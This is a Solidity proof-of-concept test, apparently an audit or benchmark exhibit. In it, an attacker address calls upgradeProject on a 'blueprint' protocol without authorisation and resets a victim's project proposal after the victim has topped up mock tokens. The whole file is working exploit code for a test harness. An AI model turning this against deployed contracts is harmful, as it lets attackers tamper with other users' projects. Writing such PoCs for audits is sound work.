// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_234_L11_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Admin adds mockToken as payment address
        blueprint.addPaymentAddress(address(mockToken));

        // Victim creates a project with a proposal request
        vm.prank(VICTIM);
        blueprint.createProjectIDAndProposalRequest(projectId, "base64RecParam", "serverURL");

        // Victim does dust and large top-ups
        mockToken.mint(VICTIM, 100e18 + 1);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(VICTIM);
        blueprint.userTopUp(address(mockToken), 1);
        vm.prank(VICTIM);
        blueprint.userTopUp(address(mockToken), 100e18);

        // Verify project has active proposal
        (, bytes32 reqProposalBefore, ) = blueprint.getProjectInfo(projectId);
        assertTrue(reqProposalBefore != bytes32(0), "no proposal before attack");

        // Attacker calls upgradeProject to reset project data
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", projectId);
        bool ok = _bypass("anyoneUpgradesProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Verify project data was reset
        (, bytes32 reqProposalAfter, ) = blueprint.getProjectInfo(projectId);
        assertEq(reqProposalAfter, bytes32(0), "proposal not reset");
    }
}
